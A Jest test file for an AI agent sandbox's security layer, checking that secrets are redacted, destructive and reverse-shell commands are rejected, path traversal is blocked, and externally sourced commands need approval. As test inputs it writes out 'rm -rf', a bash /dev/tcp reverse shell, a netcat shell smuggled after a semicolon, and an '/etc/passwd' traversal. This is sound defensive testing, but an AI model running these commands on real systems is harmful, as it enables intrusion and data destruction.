import { PolicyEngine } from '../../src/security/PolicyEngine';
import { CommandGate } from '../../src/security/CommandGate';
import { PathGate } from '../../src/security/PathGate';
import { SecretRedactor } from '../../src/security/SecretRedactor';
import { Teammate } from '../../src/domain/BasicEntities';
import * as path from 'path';
import { Task } from '../../src/domain/Task';

describe('Threat Mitigation (C-Severity)', () => {
  const engine = new PolicyEngine();
  const mockTask: Task = { id: 'task_1', title: 'mock', state: 'DRAFT', description: '' } as any;

  const createActor = (profile: string): Teammate => ({
    id: 'tmate_1',
    schema_version: "1.0.0",
    name: 'Agent',
    capabilities: [{ name: 'profile', description: profile }],
    health: 'READY'
  });

  it('TH-01: Secret in transcript (C) is mitigated by SecretRedactor', () => {
    const redactor = new SecretRedactor();
    redactor.registerSecret('critical-db-password', 'DB_PASS');
    const transcriptLine = 'Agent says: I found the password, it is critical-db-password';
    expect(redactor.redactString(transcriptLine)).toBe('Agent says: I found the password, it is ***REDACTED:DB_PASS***');
  });

  // TH-02 (Secret committed) requires git integration, but at the policy level:
  // we ensure write actions are constrained.

  it('TH-06: Destructive command (C) is mitigated by CommandGate & PolicyEngine', () => {
    // 1. PolicyEngine treats it as deny for 'coding' profile
    const actor = createActor('coding');
    const result = engine.evaluate({
      actor,
      permissionClass: 'shell_safe',
      action: 'exec',
      command: 'rm -rf /usr/local',
      task: mockTask
    });
    expect(result).toBe('deny');
  });

  it('TH-07: Shell injection (C) is mitigated by CommandGate', () => {
    expect(CommandGate.validate('bash -i >& /dev/tcp/10.0.0.1/8080 0>&1')).toBe(false);
    expect(CommandGate.validate('ls; nc -e /bin/sh 10.0.0.1 1234')).toBe(false);
  });

  it('TH-08: Path traversal (C) is mitigated by PathGate and PolicyEngine', () => {
    const root = path.resolve('/workspace/lease-1');
    expect(PathGate.isPathWithinLease('/workspace/lease-1/../../etc/passwd', root)).toBe(false);

    const actor = createActor('coding');
    const result = engine.evaluate({
      actor,
      permissionClass: 'project_write',
      action: 'write',
      path: '/etc/passwd',
      workspaceLeaseRoot: root,
      task: mockTask
    });
    expect(result).toBe('deny');
  });

  it('TH-09: Prompt injection privilege (C) is mitigated by provenance checking', () => {
    const actor = createActor('coding');
    const result = engine.evaluate({
      actor,
      permissionClass: 'shell_safe',
      action: 'exec',
      command: 'echo "hello"',
      provenance: 'external', // External content trying to trigger shell
      task: mockTask
    });
    expect(result).toBe('APPROVAL_REQUESTED'); // escalated from allow to ask
  });

  it('TH-10: Reviewer writes (C) is mitigated by PolicyEngine', () => {
    const reviewer = createActor('review-only');
    const result = engine.evaluate({
      actor: reviewer,
      permissionClass: 'project_write',
      action: 'write',
      path: '/workspace/lease-1/src/index.ts',
      workspaceLeaseRoot: '/workspace/lease-1',
      task: mockTask
    });
    expect(result).toBe('deny');
  });

  // TH-12: Network exfiltration (C)
  it('TH-12: Network exfiltration (C) is mitigated by external_network policy', () => {
    const actor = createActor('coding');
    const result = engine.evaluate({
      actor,
      permissionClass: 'external_network',
      action: 'connect',
      task: mockTask
    });
    // coding profile has external_network: 'policy', which evaluates to ask by default in v1
    expect(result).toBe('APPROVAL_REQUESTED');
  });
});
